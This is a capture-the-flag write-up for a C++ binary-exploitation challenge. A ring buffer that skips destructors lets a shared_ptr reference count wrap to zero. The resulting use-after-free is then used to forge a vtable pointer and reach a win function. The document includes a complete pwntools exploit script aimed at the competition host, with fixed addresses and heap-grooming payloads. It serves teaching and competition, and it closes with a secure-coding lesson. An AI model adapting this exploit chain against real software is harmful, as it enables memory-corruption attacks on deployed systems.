# CPP-BBQ — Pwn (936 pts)

**Flag:** `grey{migrating_to_rust_soon_8bc766f8436fb0db}`

## Challenge

> CPP = c plus plus
> BBQ = battle blacksmith quit

**Remote:** `nc challs.nusgreyhats.org 31067` — send the team token immediately after connecting (the instancer/gate expects it; the dist Dockerfile omits the token-check front service).

A menu-driven C++ game (battle / blacksmith / quit). The provided `updated_dist.zip` includes the C++ source (`chall.cpp`), a prebuilt binary, and a Docker build matching the remote service.

## Recon

Binary properties (`checksec`):

- Architecture: amd64, ELF 64-bit
- PIE: **disabled** (no-PIE) — code/data at fixed addresses
- RELRO: **Full**
- Stack canary: **enabled**
- NX: **enabled**
- SHSTK / IBT: **enabled** (Intel CET shadow stack + indirect-branch tracking)

With source in hand, static analysis is straightforward. Key symbols at fixed addresses:

| Symbol | Address |
|---|---|
| `win()` | `0x402476` |
| `notifications` (global RingBuffer) | `0x40E2C0` |

`win()` calls `system("/bin/cat flag.txt")` and exits — a clean one-shot win primitive.

The game has three menu-level commands: `battle` (earn item rewards), `blacksmith` (buy/rename/inspect inventory items), and `quit`. Item types are `Sword`, `Potion`, and `Rock`, stored as `shared_ptr<Item>` (`item_t`). The player buys items into their inventory (`player.inventory`, a `vector<item_t>`).

## Vulnerability / key insight

### Bug 1 — `RingBuffer::emplace` skips the destructor of overwritten slots

The `RingBuffer<T, N>` template stores $N$ objects in raw aligned storage and tracks a `head` index:

```cpp
template<class T, size_t N>
class RingBuffer {
    alignas(T) unsigned char storage[N][sizeof(T)];
    size_t head = 0;
public:
    template<class... Args>
    void emplace(Args&&... args) {
        void* slot = storage[head];
        ::new (slot) T(std::forward<Args>(args)...);   // placement-new, no destructor call first
        head = (head + 1) % N;
    }
};
```

**The bug:** `emplace` calls placement-new directly on `slot`. If the slot previously held a live object (i.e., after the ring has wrapped), the old object's destructor is never called. For `ItemReceivedNotification`, which holds a `shared_ptr<Item>`, this means the shared_ptr's destructor — which would decrement the control block's strong reference count — is silently skipped.

### Bug 2 — `shared_ptr` strong-count wrapping via phantom lost decrements

Each call to `battle()` executes:

```cpp
auto reward = items[1];   // shared_ptr<Potion> copy: count++
for (uint32_t i = 0; i < reward_count; i++) {
    notifications.emplace(ItemReceivedNotification{ .item = reward, ... });
}
// reward destructs at end of scope: count--
```

For every emplace:
- **Fresh slot** (first fill of the ring, $N = 2^{20}$ slots): placement-new copies `reward` into the slot → count increments by 1. Net: $+1$ permanent reference in the ring.
- **Overwrite slot** (ring has wrapped; slot already holds a live `ItemReceivedNotification`): the old `shared_ptr<Item>` in that slot is overwritten in memory without its destructor being called. The decrement that should accompany that destruction is permanently lost. The new placement-new copy increments the count. Net: $+1$ permanent (same as fresh), but also $+1$ extra compared to normal rotation (which would net $0$).

After the ring is full ($2^{20}$ live copies), each additional overwrite adds $+1$ to the count that should not be there. Starting Potion count $= 2$ (one in `items[]`, one in `player.inventory[]`), the total count after queueing $\sum_{k=2}^{31} 2^k = 2^{32} - 4$ rewards is:

$$C = 2 + 2^{20} + (2^{32} - 4 - 2^{20}) \cdot 1 = 2 + 2^{32} - 4 = 2^{32} - 2 = \texttt{0xFFFFFFFE}$$

(The $2^{20}$ term accounts for the initial ring fill, and the remaining overwrites each contribute one extra lost decrement. The local `reward` variable's $+1/-1$ per battle round cancels out.)

### Bug 3 — count reaches 0 while inventory still holds a live pointer (UAF)

The final $2^1 = 2$ battle round:
- `reward = items[1]`: count $= \texttt{0xFFFFFFFE} + 1 = \texttt{0xFFFFFFFF}$
- 2 emplaces (both into overwrite slots): each lost decrement gives net $+1$. Count: $\texttt{0xFFFFFFFF} + 2 = \texttt{0x100000001} \equiv 1 \pmod{2^{32}}$
- `reward` goes out of scope: count $= 1 - 1 = 0$ → the shared_ptr control block destructs the managed `Potion` object, **freeing its memory**.
- `player.inventory[1]` still holds a `shared_ptr<Potion>` pointing to the freed chunk — **use-after-free**.

### General lesson

`RingBuffer` or circular queue implementations that use placement-new over raw storage must explicitly call `slot->~T()` before reusing a slot that holds a live object. Skipping this is a T0 destructor-omission bug. With C++ RAII types like `shared_ptr`, each omitted destructor call leaks a reference decrement; with enough such omissions the count can be driven through an integer wraparound, producing a phantom free of a still-reachable object.

## Exploitation

### Step 1 — Setup: buy Sword and Potion

```
blacksmith > buy 0   (Sword → inventory[0])
blacksmith > buy 1   (Potion → inventory[1]; strong count = 2)
back
```

### Step 2 — Drive the Potion refcount to 0xFFFFFFFE

Run battle rounds in descending power order ($2^{31}, 2^{30}, \ldots, 2^2$). In each round, answer the oracle (`option == (round*round + round + 1) % 3`) correctly and choose "yes" to double up until the target power, then "no" to stop.

Queuing $2^{31} + \ldots + 2^2 = 2^{32} - 4$ rewards takes the Potion's control-block strong count (treated as a 32-bit integer) from 2 to `0xFFFFFFFE`, via the lost-decrement wrap mechanism above.

### Step 3 — Final 2^1 battle: trigger the UAF free

Queue $2^1 = 2$ rewards. With count at `0xFFFFFFFF` during the battle, the 2 extra lost decrements + the `reward` local's final destruction drive count to 0. The Potion is freed into tcache. `player.inventory[1]` is now a dangling pointer.

### Step 4 — Heap groom: plant a fake Item in the freed chunk

Re-enter the blacksmith and `rename 0` (Sword) with a 255-byte payload (`seeded_fake(notifications)`). The `std::string` assignment internally grows through a 0x50 heap allocation, transiently consuming the freed Potion chunk, then frees it back to tcache while retaining the first bytes of the payload. After this two-step grow, the freed chunk (now back in tcache) contains the grooming payload, which includes pointers into the fixed-address `notifications` global buffer.

```python
def seeded_fake(notifications, total=255):
    payload = bytearray(b"A" * total)
    payload[16:24] = p64(notifications)
    payload[24:32] = p64(notifications + 0x10)
    payload[32:40] = p64(0)
    payload[40:48] = p64(0x100)
    return bytes(payload)
```

### Step 5 — Write `win` over the forged vptr via stale rename

`rename 1 <p64(win)>` calls `player.inventory[1]->name = p64(win)` through the stale UAF pointer. This writes `WIN` (`0x402476`) over the vtable pointer position in the fake Item structure groomed into the freed chunk.

```python
send_name(io, 1, p64(win))   # p64(0x402476) = b'\x76\x24\x40\x00\x00\x00\x00\x00'
```

### Step 6 — Trigger virtual dispatch: `inspect 1`

`inspect 1` calls `player.inventory[1]->inspect()` — a virtual dispatch through the fake vptr. The vtable pointer now holds `WIN`, so the indirect call jumps directly to `win()`, which executes `system("/bin/cat flag.txt")` and prints the flag.

### Full solve script

```python
#!/usr/bin/env python3
import argparse
import os
import re
import struct
import sys
import time

from pwn import context, process, remote

HOST = "challs.nusgreyhats.org"
PORT = 31067

ITEMS_VEC = 0x340E2D0
ITEM_VPTR = 0x4095E8
NOTIFICATIONS = 0x40E2C0
WIN = 0x402476
WS = set(b" \t\n\r\v\f")


def p64(x):
    return struct.pack("<Q", x)


def u64(x):
    return struct.unpack("<Q", x.ljust(8, b"\0"))[0]


def oracle(round_no):
    return (round_no * round_no + round_no + 1) % 3


def has_ws(buf):
    return any(c in WS for c in buf)


def send_name(io, idx, payload):
    if has_ws(payload):
        bad = [(i, payload[i]) for i in range(len(payload)) if payload[i] in WS]
        raise ValueError(f"payload contains formatted-input whitespace bytes: {bad[:8]}")
    io.sendline(b"rename %d " % idx + payload)
    io.recvuntil(b"Renamed.\n", timeout=10)
    io.recvuntil(b"blacksmith> ", timeout=10)


def seeded_fake(notifications, total=255):
    payload = bytearray(b"A" * total)
    payload[16:24] = p64(notifications)
    payload[24:32] = p64(notifications + 0x10)
    payload[32:40] = p64(0)
    payload[40:48] = p64(0x100)
    return bytes(payload)


def fake_vptr_to_notifications(notifications):
    payload = bytearray(b"B" * 71)
    payload[16:24] = p64(notifications)
    return bytes(payload)


def start(args):
    if args.local:
        cwd = args.cwd or os.path.dirname(os.path.abspath(args.local)) or None
        io = process([os.path.abspath(args.local)], cwd=cwd)
    else:
        token = args.token or os.environ.get("TEAM_TOKEN")
        if not args.no_token and not token:
            raise SystemExit("set TEAM_TOKEN for remote")
        io = remote(args.host, args.port)
        if not args.no_token:
            io.sendline(token.encode())
    io.recvuntil(b"> ", timeout=20)
    return io


def enter_blacksmith(io):
    io.sendline(b"blacksmith")
    io.recvuntil(b"blacksmith> ", timeout=10)


def leave_blacksmith(io):
    io.sendline(b"back")
    io.recvuntil(b"> ", timeout=10)


def buy(io, item_id):
    io.sendline(b"buy %d" % item_id)
    io.recvuntil(b"Bought ", timeout=10)
    data = io.recvuntil(b".\n", timeout=10)[:-2]
    io.recvuntil(b"blacksmith> ", timeout=10)
    return data


def setup_inventory(io):
    enter_blacksmith(io)
    buy(io, 0)
    buy(io, 1)
    leave_blacksmith(io)


def battle_power(io, power):
    reward = 1 << power
    io.sendline(b"battle")
    for r in range(power + 1):
        io.recvuntil(f"Round {r}> ".encode(), timeout=20)
        io.sendline(str(oracle(r)).encode())
        io.recvuntil(b"Double up? ", timeout=20)
        io.sendline(b"no" if r == power else b"yes")
    t0 = time.time()
    io.recvuntil(f"Rewards queued: {reward}\n".encode(), timeout=1900)
    io.recvuntil(b"> ", timeout=20)
    dt = time.time() - t0
    print(f"[+] queued 2^{power} rewards in {dt:.1f}s", file=sys.stderr)


def wrap_and_free(io):
    # Potion strong count is 2 after `buy 1`. Queue 2^31+...+2^2 first,
    # leaving count 0xfffffffe; the final 2^1 battle then makes the local
    # reward destructor observe count 1 and frees the still-referenced chunk.
    for power in list(range(31, 1, -1)) + [1]:
        battle_power(io, power)


def exploit(args):
    notifications = int(args.notifications, 0)
    win = int(args.win, 0)
    io = start(args)
    setup_inventory(io)
    if args.skip_wrap:
        io.sendline(b"forcefree")
        io.recvuntil(b"> ", timeout=10)
    else:
        wrap_and_free(io)

    enter_blacksmith(io)
    # The long input string grows through a 0x50 allocation, consuming the
    # freed Potion chunk as a transient buffer. When it grows again, that chunk
    # is freed back to tcache but still contains the first bytes of our input:
    # a fake Item plus a fake std::string for the next stale rename.
    send_name(io, 0, seeded_fake(notifications))
    send_name(io, 1, p64(win))
    io.sendline(b"inspect 1")

    out = io.recvall(timeout=20)
    sys.stdout.buffer.write(out)
    m = re.search(rb"grey\{[^}\n]*\}", out)
    if not m:
        raise SystemExit("flag not found in output")
    flag = m.group(0).decode()
    print(f"\nFLAG={flag}")
    if args.nonce:
        print(f"VERIFY-{args.nonce}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    ap.add_argument("--token", default="")
    ap.add_argument("--no-token", action="store_true", help="connect to a local TCP service without the team-token gate")
    ap.add_argument("--local", help="local binary path")
    ap.add_argument("--cwd", help="working directory for --local; defaults to the binary directory")
    ap.add_argument("--skip-wrap", action="store_true")
    ap.add_argument("--notifications", default=hex(NOTIFICATIONS))
    ap.add_argument("--win", default=hex(WIN))
    ap.add_argument("--nonce", default=os.environ.get("VERIFY_NONCE", ""))
    ap.add_argument("--log", default="info")
    args = ap.parse_args()
    context.log_level = args.log
    exploit(args)


if __name__ == "__main__":
    main()
```

Remote run: 2026-06-30 17:27–17:38 UTC (approximately 11 minutes wall-clock, dominated by queueing $2^{32}-4$ battle rewards through 30 sequential battle rounds).

## Flag + lesson

`grey{migrating_to_rust_soon_8bc766f8436fb0db}`

A `RingBuffer::emplace` that calls placement-new without first destructing the incumbent object silently bleeds a reference-count decrement every time a slot is overwritten. The strong count for the `Potion`'s shared_ptr control block is a 32-bit integer stored in a global ring of $2^{20}$ slots; by queueing $\sum_{k=2}^{31} 2^k = 2^{32}-4$ battle rewards the attacker accumulates enough lost decrements to wrap the count from 2 to `0xFFFFFFFE`, then a final $2^1$ batch pushes it through 0, triggering a free while `player.inventory[1]` still holds the pointer. A subsequent heap-groom rename reclaims the freed chunk through a transient `std::string` reallocation, plants a fake `Item` structure there, and a stale rename through the UAF pointer overwrites the vtable pointer with `win` (`0x402476`). The `inspect` command dispatches virtually through the forged vptr directly into `win()`. Lesson: RAII containers that store live objects in raw aligned storage must call the incumbent destructor before reusing a slot — and `shared_ptr` refcount wrapping is a real attack surface on no-PIE targets where any address can be planted without a leak.
